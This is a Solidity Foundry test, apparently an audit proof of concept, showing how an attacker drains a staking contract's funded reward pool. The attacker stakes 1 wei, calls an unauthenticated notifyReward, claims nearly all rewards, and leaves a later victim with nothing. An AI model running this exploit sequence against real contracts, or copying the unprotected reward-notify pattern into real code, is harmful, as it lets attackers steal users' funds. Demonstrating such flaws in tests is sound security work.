// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract MockToken is IERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    function mint(address to, uint256 amt) external { balanceOf[to] += amt; }
    function approve(address s, uint256 amt) external returns (bool) { allowance[msg.sender][s] = amt; return true; }
    function transfer(address to, uint256 amt) external returns (bool) { balanceOf[msg.sender] -= amt; balanceOf[to] += amt; return true; }
    function transferFrom(address f, address to, uint256 amt) external returns (bool) { allowance[f][msg.sender] -= amt; balanceOf[f] -= amt; balanceOf[to] += amt; return true; }
}

contract ResidualTest is Test {
    function test_phantomNotifyDrainsPool() public {
        MockToken st = new MockToken();
        MockToken rw = new MockToken();
        Protocol p = new Protocol(address(st), address(rw));
        rw.mint(address(p), 1000e18);           // the real, funded reward pool

        address attacker = address(0xA11CE);
        address victim = address(0xBEEF);

        // attacker is the first staker: 1 wei
        st.mint(attacker, 1);
        vm.startPrank(attacker);
        st.approve(address(p), 1);
        p.stake(1);
        p.notifyReward(1000e18);                // no auth, no tokens pulled
        p.claim();
        vm.stopPrank();

        uint256 stolen = rw.balanceOf(attacker);

        // victim then stakes 1000e18 and gets nothing
        st.mint(victim, 1000e18);
        vm.startPrank(victim);
        st.approve(address(p), 1000e18);
        p.stake(1000e18);
        p.claim();
        vm.stopPrank();

        emit log_named_uint("attacker got", stolen);
        emit log_named_uint("victim got  ", rw.balanceOf(victim));
        assertGt(stolen, 900e18, "phantom notify paid the attacker funded rewards");
    }
}
